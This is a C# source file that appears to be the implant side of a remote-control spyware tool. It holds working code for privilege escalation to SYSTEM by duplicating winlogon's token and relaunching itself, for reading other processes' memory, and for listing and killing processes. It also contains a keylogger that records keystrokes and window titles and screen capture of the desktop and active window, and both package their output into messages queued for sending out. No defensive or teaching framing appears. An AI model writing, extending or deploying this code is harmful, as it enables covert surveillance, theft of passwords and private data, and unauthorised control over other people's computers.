using System;
using System.ComponentModel;
using System.Diagnostics;
using System.Diagnostics.Metrics;
using System.Drawing;
using System.Runtime.InteropServices;
using System.Security.Cryptography.X509Certificates;
using System.Security.Principal;
using System.Text;
using System.Windows.Forms;
using UsingProtobuf;

namespace SystemControl
{
    public static class ElevateClass
    {
        #region P/Invoke Declarations

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct STARTUPINFO
        {
            public int cb;
            public string lpReserved;
            public string lpDesktop;
            public string lpTitle;
            public int dwX, dwY, dwXSize, dwYSize;
            public int dwXCountChars, dwYCountChars;
            public int dwFillAttribute;
            public int dwFlags;
            public short wShowWindow;
            public short cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput, hStdOutput, hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PROCESS_INFORMATION
        {
            public IntPtr hProcess;
            public IntPtr hThread;
            public int dwProcessId;
            public int dwThreadId;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct SECURITY_ATTRIBUTES
        {
            public int nLength;
            public IntPtr lpSecurityDescriptor;
            public bool bInheritHandle;
        }

        const uint TOKEN_DUPLICATE = 0x0002;
        const uint TOKEN_QUERY = 0x0008;
        const uint TOKEN_ASSIGN_PRIMARY = 0x0001;
        const uint TOKEN_ALL_ACCESS = 0xF01FF;

        const uint LOGON_WITH_PROFILE = 0x00000001;
        const uint LOGON_NETCREDENTIALS_ONLY = 0x00000002;

        const uint CREATE_UNICODE_ENVIRONMENT = 0x00000400;
        const uint CREATE_NEW_CONSOLE = 0x00000010;

        const int SECURITY_IMPERSONATION = 2;
        const int TOKEN_PRIMARY = 1; // TokenPrimary

        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CreateProcessWithTokenW(
            IntPtr hToken,
            uint dwLogonFlags,
            string lpApplicationName,
            string lpCommandLine,
            uint dwCreationFlags,
            IntPtr lpEnvironment,
            string lpCurrentDirectory,
            ref STARTUPINFO lpStartupInfo,
            out PROCESS_INFORMATION lpProcessInformation);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr OpenProcess(
            uint dwDesiredAccess,
            bool bInheritHandle,
            int dwProcessId);

        [DllImport("advapi32.dll", SetLastError = true)]
        static extern bool OpenProcessToken(
            IntPtr ProcessHandle,
            uint DesiredAccess,
            out IntPtr TokenHandle);

        [DllImport("advapi32.dll", SetLastError = true)]
        static extern bool DuplicateTokenEx(
            IntPtr hExistingToken,
            uint dwDesiredAccess,
            ref SECURITY_ATTRIBUTES lpTokenAttributes,
            int ImpersonationLevel,
            int TokenType,
            out IntPtr phNewToken);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CloseHandle(IntPtr hObject);

        [DllImport("kernel32.dll")]
        static extern uint GetLastError();

        #endregion

        // ---------------------------------------------------------------
        // Launch a process under a token duplicated from another process
        // ---------------------------------------------------------------
        static void LaunchAsUser(int sourcePid, string exePath)
        {
            // 1. Open the source process
            IntPtr hProcess = OpenProcess(0x0400 /*PROCESS_QUERY_INFORMATION*/, false, sourcePid);
            if (hProcess == IntPtr.Zero)
                throw new Exception($"OpenProcess failed: {Marshal.GetLastWin32Error()}");

            try
            {
                // 2. Open its token
                if (!OpenProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_QUERY, out IntPtr hToken))
                    throw new Exception($"OpenProcessToken failed: {Marshal.GetLastWin32Error()}");

                try
                {
                    // 3. Duplicate as a PRIMARY token
                    var sa = new SECURITY_ATTRIBUTES { nLength = Marshal.SizeOf<SECURITY_ATTRIBUTES>() };

                    if (!DuplicateTokenEx(
                            hToken,
                            TOKEN_ALL_ACCESS,
                            ref sa,
                            SECURITY_IMPERSONATION,  // SecurityImpersonation
                            TOKEN_PRIMARY,           // TokenPrimary
                            out IntPtr hPrimaryToken))
                    {
                        throw new Exception($"DuplicateTokenEx failed: {Marshal.GetLastWin32Error()}");
                    }

                    try
                    {
                        // 4. Launch the process with the duplicated token
                        var si = new STARTUPINFO { cb = Marshal.SizeOf<STARTUPINFO>() };

                        bool ok = CreateProcessWithTokenW(
                            hPrimaryToken,
                            LOGON_WITH_PROFILE,
                            exePath,                              // application path
                            null,                                 // command line
                            CREATE_UNICODE_ENVIRONMENT | CREATE_NEW_CONSOLE,
                            IntPtr.Zero,                          // inherit environment
                            null,                                 // inherit current dir
                            ref si,
                            out PROCESS_INFORMATION pi);

                        if (!ok)
                            throw new Exception($"CreateProcessWithTokenW failed: {Marshal.GetLastWin32Error()}");

                        Console.WriteLine($"Process launched! PID = {pi.dwProcessId}");

                        CloseHandle(pi.hProcess);
                        CloseHandle(pi.hThread);
                    }
                    finally { CloseHandle(hPrimaryToken); }
                }
                finally { CloseHandle(hToken); }
            }
            finally { CloseHandle(hProcess); }
        }
        static bool HasSystemCredentials()
        {
            using var identity = WindowsIdentity.GetCurrent();
            return identity.IsSystem;
        }
        public static ProtobufMessage ElevateToSystem()
        {
            // Replace 1234 with a real PID (e.g., explorer.exe for current user context).
            // Requires SeImpersonatePrivilege (and SeDebugPrivilege to open arbitrary PIDs).
            if (!HasSystemCredentials())
            {
                try
                {
                    Console.WriteLine("Process is NOT running with SYSTEM credentials.");
                    int logonPid = Process.GetProcessesByName("winlogon")[0].Id;
                    string exePath = Environment.ProcessPath
        ?? Process.GetCurrentProcess().MainModule!.FileName;
                    LaunchAsUser(logonPid, exePath);
                    Environment.Exit(0 );
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"Error: {ex.Message}");
                }
            }else
                Console.WriteLine("Process is running with SYSTEM credentials.");
            return new ProtobufMessage { ProtobufType = "null", ProtobufData = null };
        }
    }
    public static class Win32Native
    {
        public const uint PROCESS_BASIC_INFORMATION = 0;

        [Flags]
        public enum OpenProcessDesiredAccessFlags : uint
        {
            PROCESS_VM_READ = 0x0010,
            PROCESS_QUERY_INFORMATION = 0x0400,
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct ProcessBasicInformation
        {
            public IntPtr Reserved1;
            public IntPtr PebBaseAddress;
            [MarshalAs(UnmanagedType.ByValArray, SizeConst = 2)]
            public IntPtr[] Reserved2;
            public IntPtr UniqueProcessId;
            public IntPtr Reserved3;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct UnicodeString
        {
            public ushort Length;
            public ushort MaximumLength;
            public IntPtr Buffer;
        }

        // This is not the real struct!
        // I faked it to get ProcessParameters address.
        // Actual struct definition:
        // https://learn.microsoft.com/en-us/windows/win32/api/winternl/ns-winternl-peb
        [StructLayout(LayoutKind.Sequential)]
        public struct PEB
        {
            [MarshalAs(UnmanagedType.ByValArray, SizeConst = 4)]
            public IntPtr[] Reserved;
            public IntPtr ProcessParameters;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct RtlUserProcessParameters
        {
            [MarshalAs(UnmanagedType.ByValArray, SizeConst = 16)]
            public byte[] Reserved1;
            [MarshalAs(UnmanagedType.ByValArray, SizeConst = 10)]
            public IntPtr[] Reserved2;
            public UnicodeString ImagePathName;
            public UnicodeString CommandLine;
        }

        [DllImport("ntdll.dll")]
        public static extern uint NtQueryInformationProcess(
            IntPtr ProcessHandle,
            uint ProcessInformationClass,
            IntPtr ProcessInformation,
            uint ProcessInformationLength,
            out uint ReturnLength);

        [DllImport("kernel32.dll")]
        public static extern IntPtr OpenProcess(
            OpenProcessDesiredAccessFlags dwDesiredAccess,
            [MarshalAs(UnmanagedType.Bool)] bool bInheritHandle,
            uint dwProcessId);

        [DllImport("kernel32.dll")]
        [return: MarshalAs(UnmanagedType.Bool)]
        public static extern bool ReadProcessMemory(
            IntPtr hProcess, IntPtr lpBaseAddress, IntPtr lpBuffer,
            uint nSize, out uint lpNumberOfBytesRead);

        [DllImport("kernel32.dll")]
        [return: MarshalAs(UnmanagedType.Bool)]
        public static extern bool CloseHandle(IntPtr hObject);

        [DllImport("shell32.dll", SetLastError = true,
            CharSet = CharSet.Unicode, EntryPoint = "CommandLineToArgvW")]
        public static extern IntPtr CommandLineToArgv(string lpCmdLine, out int pNumArgs);

        private static bool ReadStructFromProcessMemory<TStruct>(
            IntPtr hProcess, IntPtr lpBaseAddress, out TStruct val)
        {
            val = default;
            var structSize = Marshal.SizeOf<TStruct>();
            var mem = Marshal.AllocHGlobal(structSize);
            try
            {
                if (Win32Native.ReadProcessMemory(
                    hProcess, lpBaseAddress, mem, (uint)structSize, out var len) &&
                    (len == structSize))
                {
                    val = Marshal.PtrToStructure<TStruct>(mem);
                    return true;
                }
            }
            finally
            {
                Marshal.FreeHGlobal(mem);
            }
            return false;
        }

        public static string ErrorToString(int error) =>
            new string[]
            {
            "Success",
            "Failed to open process for reading",
            "Failed to query process information",
            "PEB address was null",
            "Failed to read PEB information",
            "Failed to read process parameters",
            "Failed to read command line from process"
            }[Math.Abs(error)];

        public static int Retrieve(Process process, out string commandLine)
        {
            int rc = 0;
            commandLine = null;
            var hProcess = Win32Native.OpenProcess(
                Win32Native.OpenProcessDesiredAccessFlags.PROCESS_QUERY_INFORMATION |
                Win32Native.OpenProcessDesiredAccessFlags.PROCESS_VM_READ, false, (uint)process.Id);
            if (hProcess != IntPtr.Zero)
            {
                try
                {
                    var sizePBI = Marshal.SizeOf<Win32Native.ProcessBasicInformation>();
                    var memPBI = Marshal.AllocHGlobal(sizePBI);
                    try
                    {
                        var ret = Win32Native.NtQueryInformationProcess(
                            hProcess, Win32Native.PROCESS_BASIC_INFORMATION, memPBI,
                            (uint)sizePBI, out var len);
                        if (0 == ret)
                        {

                            var pbiInfo = Marshal.PtrToStructure<Win32Native.ProcessBasicInformation>(memPBI);
                            if (pbiInfo.PebBaseAddress != IntPtr.Zero)
                            {
                                if (ReadStructFromProcessMemory<Win32Native.PEB>(hProcess,
                                    pbiInfo.PebBaseAddress, out var pebInfo))
                                {
                                    if (ReadStructFromProcessMemory<Win32Native.RtlUserProcessParameters>(
                                        hProcess, pebInfo.ProcessParameters, out var ruppInfo))
                                    {
                                        var clLen = ruppInfo.CommandLine.MaximumLength;
                                        var memCL = Marshal.AllocHGlobal(clLen);
                                        try
                                        {
                                            if (Win32Native.ReadProcessMemory(hProcess,
                                                ruppInfo.CommandLine.Buffer, memCL, clLen, out len))
                                            {
                                                commandLine = Marshal.PtrToStringUni(memCL);
                                                rc = 0;
                                            }
                                            else
                                            {
                                                // couldn't read command line buffer
                                                rc = -6;
                                            }
                                        }
                                        finally
                                        {
                                            Marshal.FreeHGlobal(memCL);
                                        }
                                    }
                                    else
                                    {
                                        // couldn't read ProcessParameters
                                        rc = -5;
                                    }
                                }
                                else
                                {
                                    // couldn't read PEB information
                                    rc = -4;
                                }
                            }
                            else
                            {
                                // PebBaseAddress is null
                                rc = -3;
                            }
                        }
                        else
                        {
                            // NtQueryInformationProcess failed
                            rc = -2;
                        }
                    }
                    finally
                    {
                        Marshal.FreeHGlobal(memPBI);
                    }
                }
                finally
                {
                    Win32Native.CloseHandle(hProcess);
                }
            }
            else
            {
                // couldn't open process for VM read
                rc = -1;
            }
            return rc;
        }

        public static IReadOnlyList<string> CommandLineToArgs(string commandLine)
        {
            if (string.IsNullOrEmpty(commandLine)) { return Array.Empty<string>(); }

            var argv = Win32Native.CommandLineToArgv(commandLine, out var argc);
            if (argv == IntPtr.Zero)
            {
                throw new Win32Exception(Marshal.GetLastWin32Error());
            }
            try
            {
                var args = new string[argc];
                for (var i = 0; i < args.Length; ++i)
                {
                    var p = Marshal.ReadIntPtr(argv, i * IntPtr.Size);
                    args[i] = Marshal.PtrToStringUni(p);
                }
                return args.ToList().AsReadOnly();
            }
            finally
            {
                Marshal.FreeHGlobal(argv);
            }
        }
    }
    public class ProcessManagemet
    {
        private static List<string> ProcessNames = new List<string>();
        private static List<long> ProcessesWorkingTime = new List<long>();
        private static List<int> ProcessesID = new List<int>();
        public static ProtobufMessage GetRunningProcessesStatus(string none = "none")
        {
            Console.WriteLine("Lunched Process status");
            ProcessNames.Clear();
            ProcessesWorkingTime.Clear();
            Process[] processes = Process.GetProcesses();
            foreach (Process process in processes)
            {
                try
                {
                    TimeSpan currentUptime = DateTime.Now.Subtract(process.StartTime);
                    long seconds = (long)currentUptime.TotalSeconds;
                    ProcessNames.Add(process.ProcessName);
                    ProcessesWorkingTime.Add(seconds);
                    ProcessesID.Add(process.Id);
                }
                catch (Exception ex)
                {
                    Console.WriteLine(ex.ToString());
                }
            }

            return new ProtobufMessage() { ProtobufType = "CurrentWorkingProcessess", ProtobufData = new CurrentWorkingProcessess(ProcessNames, ProcessesWorkingTime, ProcessesID).ToByteArray() };
        }

        public static bool IsProcessRunning(string processName)
        {
            Process[] processes = Process.GetProcessesByName(processName);
            foreach (Process process in processes)
            {
                if (!process.HasExited)
                    return true;
            }
            return false;
        }
        public static bool IsProcessRunning(string[] processName)
        {
            bool result = true;
            foreach (string process in processName)
            {
                result = result && IsProcessRunning(process);
            }
            return result;
        }
        public static bool CompareProcessWorkingTime(string processName, int seconds)
        {
            try
            {
                Process[] processes = Process.GetProcessesByName(processName);
                foreach (Process process in processes)
                {
                    if (!process.HasExited)
                    {
                        process.Refresh();
                        TimeSpan currentUptime = DateTime.Now.Subtract(process.StartTime);
                        if ((int)currentUptime.TotalSeconds >= seconds)
                            return true;
                    }
                }
            }
            catch
            {
                return false;
            }
            return false;
        }
        public static bool CompareProcessesWorkingTime(string[] processName, int seconds)
        {
            bool result = true;
            foreach (string process in processName)
            {
                result = result && CompareProcessWorkingTime(process, seconds);
            }
            return result;
        }
        public static ProtobufMessage KillProcess(string name)
        {
            Process[] processes = Process.GetProcessesByName(name);
            foreach (Process process in processes)
            {
                try
                {
                    process.Kill();
                }
                catch (Exception e) { }
            }
            return new ProtobufMessage() { ProtobufType = null, ProtobufData = null };
        }
        public static ProtobufMessage KillProcesses(string[] names)
        {
            foreach (string name in names)
            {
                Process[] processes = Process.GetProcessesByName(name);
                foreach (Process process in processes)
                {
                    try
                    {
                        process.Kill();
                    }
                    catch (Exception e) { }
                }
            }
            return new ProtobufMessage() { ProtobufType = null, ProtobufData = null };
        }
    }
    public class KeyLogging
    {
        [DllImport("user32.dll")]
        public static extern int GetAsyncKeyState(Int32 i);
        private static readonly Dictionary<int, string> keys = new Dictionary<int, string>
{
    { 1, "[Left Click]" },
    { 2, "[Right Click]" },
    { 3, "[Middle Click]" },
    { 4, "[X1 Mouse]" },
    { 5, "[X2 Mouse]" },
    { 8, "[Backspace]" },
    { 9, "[TAB]" },
    { 13, "[Enter]" },
    { 16, "[Shift]" },
    { 17, "[Ctrl]" },
    { 18, "[Alt]" },
    { 19, "[Pause]" },
    { 20, "[Caps Lock]" },
    { 27, "[Esc]" },
    { 32, "[Space]" },
    { 33, "[Page Up]" },
    { 34, "[Page Down]" },
    { 35, "[End]" },
    { 36, "[Home]" },
    { 37, "[Left]" },
    { 38, "[Up]" },
    { 39, "[Right]" },
    { 40, "[Down]" },
    { 44, "[Print Screen]" },
    { 45, "[Insert]" },
    { 46, "[Delete]" },

    // Number row 0–9
    { 48, "0" },
    { 49, "1" },
    { 50, "2" },
    { 51, "3" },
    { 52, "4" },
    { 53, "5" },
    { 54, "6" },
    { 55, "7" },
    { 56, "8" },
    { 57, "9" },

    // A–Z
    { 65, "a" },
    { 66, "b" },
    { 67, "c" },
    { 68, "d" },
    { 69, "e" },
    { 70, "f" },
    { 71, "g" },
    { 72, "h" },
    { 73, "i" },
    { 74, "j" },
    { 75, "k" },
    { 76, "l" },
    { 77, "m" },
    { 78, "n" },
    { 79, "o" },
    { 80, "p" },
    { 81, "q" },
    { 82, "r" },
    { 83, "s" },
    { 84, "t" },
    { 85, "u" },
    { 86, "v" },
    { 87, "w" },
    { 88, "x" },
    { 89, "y" },
    { 90, "z" },

    { 91, "[Left Windows]" },
    { 92, "[Right Windows]" },
    { 93, "[Menu]" },

    // Numpad digits
    { 96, "0" },
    { 97, "1" },
    { 98, "2" },
    { 99, "3" },
    { 100, "4" },
    { 101, "5" },
    { 102, "6" },
    { 103, "7" },
    { 104, "8" },
    { 105, "9" },

    // Numpad operators
    { 106, "*" },
    { 107, "+" },
    { 109, "-" },
    { 110, "." },   // Decimal
    { 111, "/" },

    // F1–F24
    { 112, "[F1]" },
    { 113, "[F2]" },
    { 114, "[F3]" },
    { 115, "[F4]" },
    { 116, "[F5]" },
    { 117, "[F6]" },
    { 118, "[F7]" },
    { 119, "[F8]" },
    { 120, "[F9]" },
    { 121, "[F10]" },
    { 122, "[F11]" },
    { 123, "[F12]" },
    { 124, "[F13]" },
    { 125, "[F14]" },
    { 126, "[F15]" },
    { 127, "[F16]" },
    { 128, "[F17]" },
    { 129, "[F18]" },
    { 130, "[F19]" },
    { 131, "[F20]" },
    { 132, "[F21]" },
    { 133, "[F22]" },
    { 134, "[F23]" },
    { 135, "[F24]" },

    { 144, "[Num Lock]" },
    { 145, "[Scroll Lock]" },

    // Shift / Ctrl / Alt (L/R)
    { 160, "[Left Shift]" },
    { 161, "[Right Shift]" },
    { 162, "[Left Ctrl]" },
    { 163, "[Right Ctrl]" },
    { 164, "[Left Alt]" },
    { 165, "[Right Alt]" },

    // OEM keys (symbols on keyboard)
    { 186, ";" },
    { 187, "=" },
    { 188, "," },
    { 189, "-" },
    { 190, "." },
    { 191, "/" },
    { 192, "`" },
    { 219, "[" },
    { 220, "\\" },
    { 221, "]" },
    { 222, "'" },
    { 226, "\\" }
};
        public static ProtobufMessage LunchKeyLog(SharedBool sbool)
        {
            Console.WriteLine("Keylogger Started");
            sbool.Value = true;
            return new ProtobufMessage { ProtobufType = "null", ProtobufData = null };
        }
        public static ProtobufMessage StopKeyLog(SharedBool sbool)
        {
            Console.WriteLine("Keylogger Stopped");
            sbool.Value = false;
            return new ProtobufMessage { ProtobufType = "null", ProtobufData = null };
        }
        public static void KeyLog(SharedBool Record, SharedBool ableToSend, List<ProtobufMessage> messages, string condition = "null")
        {
            string buffer = "";
            string LastWindowName = "";
            string CurrentWindowName = "";
            string SendWindowName = "";
            ProtobufMessage message;
            message.ProtobufType = "KeyLoggerOutput";
            ableToSend.Value = false;
            Thread t = new Thread(() =>
            {
                while (true)
                {
                    while (Record.Value)
                    {
                        if (ableToSend.Value)
                        {
                            message.ProtobufData = new UsingProtobuf.KeyLoggerOutputt(condition, "KeyLog()", SendWindowName.Replace("?", ""), buffer).ToByteArray();
                            messages.Add(message);
                            buffer = "";
                            ableToSend.Value = false;
                        }
                    }
                }
            });
            t.Start();
            while (true)
            {
                Thread.Sleep(1);
                if (!Record.Value)
                    buffer = "";
                CurrentWindowName = "";
                CurrentWindowName = ProgramWindow.GetFocusedWindowTitle();
                for (int i = 0; i < 255; i++)
                {
                    int keyState = GetAsyncKeyState(i);
                    if (keyState == 1 || keyState == -32767 || keyState == 32769)
                    {
                        buffer += keys[i];
                        break;
                    }
                }
                if ((LastWindowName != CurrentWindowName) && (!string.IsNullOrEmpty(CurrentWindowName) && !string.IsNullOrEmpty(LastWindowName)))
                {
                    lock (Record)
                    {
                        buffer += $"[Switched To a new Window Called {CurrentWindowName}]";
                        SendWindowName = LastWindowName;
                        ableToSend.Value = true;
                        Thread.Sleep(30);
                    }
                }
                LastWindowName = $"{CurrentWindowName}";
                ableToSend.Value = false;
            }
        }
    }
    public class ProgramWindow
    {
        [DllImport("user32.dll", SetLastError = true)]
        static extern int MessageBoxTimeout(IntPtr hWnd, String text, String caption, uint type, Int16 wLanguageId, Int32 milliseconds);

        [DllImport("user32.dll")]
        static extern IntPtr GetForegroundWindow();

        [DllImport("user32.dll")]
        static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);

        [DllImport("user32.dll", CharSet = CharSet.Auto, ExactSpelling = true)]
        public static extern IntPtr GetDesktopWindow();

        [StructLayout(LayoutKind.Sequential)]
        private struct Rect
        {
            public int Left;
            public int Top;
            public int Right;
            public int Bottom;
        }

        [DllImport("user32.dll")]
        private static extern IntPtr GetWindowRect(IntPtr hWnd, ref Rect rect);

        public static ProtobufMessage ShowMessageBox(string text, string Title = "Message")
        {
            MessageBoxTimeout(0, text, Title, 0x30, 0, 5000);
            return new ProtobufMessage() { ProtobufType = null, ProtobufData = null };
        }

        private static Image CaptureDesktop()
        {
            return CaptureWindow(GetDesktopWindow());
        }

        private static Bitmap CaptureActiveWindow()
        {
            return CaptureWindow(GetForegroundWindow());
        }

        private static Bitmap CaptureWindow(IntPtr handle)
        {
            var rect = new Rect();
            GetWindowRect(handle, ref rect);
            var bounds = new Rectangle(rect.Left, rect.Top, rect.Right - rect.Left, rect.Bottom - rect.Top);
            var result = new Bitmap(bounds.Width, bounds.Height);

            using (var graphics = Graphics.FromImage(result))
            {
                graphics.CopyFromScreen(new Point(bounds.Left, bounds.Top), Point.Empty, bounds.Size);
            }

            return result;
        }
        private static byte[] ImageToByte(Image img)
        {
            ImageConverter converter = new ImageConverter();
            return (byte[])converter.ConvertTo(img, typeof(byte[]));
        }


        public static ProtobufMessage ScreenShotActiveWindow(string Condition)
        {
            Image img = CaptureActiveWindow();
            ScreenShotOutputt outputt = new ScreenShotOutputt(Condition, "ScreenShotActiveWindow", ImageToByte(img));

            ProtobufMessage protobuf = new ProtobufMessage() { ProtobufType = "ScreenShotOutput", ProtobufData = outputt.ToByteArray() };
            return protobuf;
        }
        public static ProtobufMessage ScreenShotDesktop(string Condition)
        {
            Image img = CaptureDesktop();
            ScreenShotOutputt outputt = new ScreenShotOutputt(Condition, "ScreenShotDesktop", ImageToByte(img));

            ProtobufMessage protobuf = new ProtobufMessage() { ProtobufType = "ScreenShotOutput", ProtobufData = outputt.ToByteArray() };
            return protobuf;
        }
        public static bool ProgramWindowIsOpened(string[] programNames)
        {
            foreach (string programName in programNames)
            {
                Process[] processes = Process.GetProcessesByName(programName);
                foreach (Process process in processes)
                {
                    if (process.MainWindowTitle != "")
                        return true;
                }
            }
            return false;
        }

        public static bool ProgramWindowIsOpened(string programName)
        {
            Process[] processes = Process.GetProcessesByName(programName);
            foreach (Process process in processes)
            {
                if (process.MainWindowTitle != "")
                    return true;
            }
            return false;
        }

        public static string GetFocusedWindowTitle()
        {
            const int nChars = 256;
            StringBuilder Buff = new StringBuilder(nChars);
            IntPtr handle = GetForegroundWindow();
            if (GetWindowText(handle, Buff, nChars) > 0)
                return Buff.ToString();
            return "";   
        }
        public static bool ProgramIsFocused(string programName)
        {
            string title = GetFocusedWindowTitle();
            if (string.IsNullOrEmpty(title)) return false;
            return title.Contains(programName);
        }
        public static bool ProgramIsFocused(string[] programNames)
        {
            const int nChars = 256;
            IntPtr handle;
            StringBuilder Buff = new StringBuilder(nChars);

            handle = GetForegroundWindow();
            if (GetWindowText(handle, Buff, nChars) > 0)
            {
                string FocusedWindowTitle = Buff.ToString();
                foreach (string programName in programNames)
                {
                    if (FocusedWindowTitle.Contains(programName))
                    {
                        return true;
                    }
                }
            }
            return false;
        }
    }
}
